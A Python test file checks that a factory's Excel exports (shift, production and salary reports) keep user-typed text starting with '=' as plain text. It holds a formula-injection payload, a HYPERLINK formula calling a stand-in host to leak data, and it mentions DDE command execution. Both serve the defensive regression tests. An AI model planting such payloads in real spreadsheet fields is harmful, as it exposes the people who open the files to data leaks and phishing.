"""Typed text stays text in every workbook the server writes («M2-20c», 03.10.2026).

A comment, a defect reason or a customer's order number starting with `=` used
to land in the director's Excel as a live formula — `=HYPERLINK(...)` is a link
that phones home, and older Excel builds ran `=cmd|...` through DDE. Each
builder is fed the same hostile string and the file is read back: the text is
in the shared-string table and no sheet holds a formula element.
"""

import io
import re
import zipfile
from datetime import date

import pandas as pd

from services.director_salary import _generate_salary_excel
from services.excel_service import (
    _generate_excel_response,
    _table_buffer,
    generate_corporate_worklog_buffer,
    generate_shift_report_buffer,
)

HOSTILE = '=HYPERLINK("http://example.invalid/?leak","Відкрити")'
ADDRESS = "http://example.invalid/phish"


def _assert_text_not_formula(buffer: io.BytesIO) -> None:
    with zipfile.ZipFile(buffer) as zf:
        sheets = [name for name in zf.namelist() if name.startswith("xl/worksheets/sheet")]
        assert sheets, "the workbook has no sheet"
        for name in sheets:
            xml = zf.read(name).decode("utf-8")
            assert not re.search(r"<f[ >]", xml), f"{name} holds a formula"
            assert "<hyperlink" not in xml, f"{name} turned an address into a link"
        shared = zf.read("xl/sharedStrings.xml").decode("utf-8")
    assert "=HYPERLINK(" in shared, "the typed string vanished instead of staying text"
    assert ADDRESS in shared


def test_the_generic_export_keeps_a_formula_as_text():
    df = pd.DataFrame([{"Працівник": HOSTILE, "Коментар": ADDRESS}])

    buffer, _ = _generate_excel_response(df, "factory_logs")

    _assert_text_not_formula(buffer)


def test_the_one_sheet_table_keeps_a_formula_as_text():
    buffer = _table_buffer("Замовлення", ["Номер", "Замовник"], [[HOSTILE, ADDRESS]])

    _assert_text_not_formula(buffer)


def test_the_shift_report_keeps_a_comment_as_text():
    att = [
        {
            "Працівник": "Тест",
            "Спеціалізація": "Паяльщик",
            "Явка": "Так",
            "Відпрацьований час": "9 год",
            "Коментар": HOSTILE,
        }
    ]
    logs = [{"Працівник": "Тест", "Виріб (Батарея)": ADDRESS, "Кількість (шт)": 5}]

    buffer = generate_shift_report_buffer(att, logs)

    _assert_text_not_formula(buffer)


def test_the_production_report_keeps_a_defect_reason_as_text():
    logs = [
        {
            "Працівник": "Тест",
            "Виріб (Батарея)": ADDRESS,
            "Тип роботи": "Паяння",
            "Придатних (шт)": 4,
            "Брак (шт)": 1,
            "Причина браку": HOSTILE,
        }
    ]

    buffer = generate_corporate_worklog_buffer(logs, date(2026, 10, 3), "Бригадир")

    _assert_text_not_formula(buffer)


def test_the_salary_sheet_keeps_a_name_as_text():
    df = pd.DataFrame([{"Працівник": HOSTILE, "Посада": ADDRESS, "Години": 9, "Зароблено": 1620}])

    buffer = _generate_salary_excel(df, date(2026, 9, 1), date(2026, 9, 30), 9.0, 1620.0, "Ставки")

    _assert_text_not_formula(buffer)
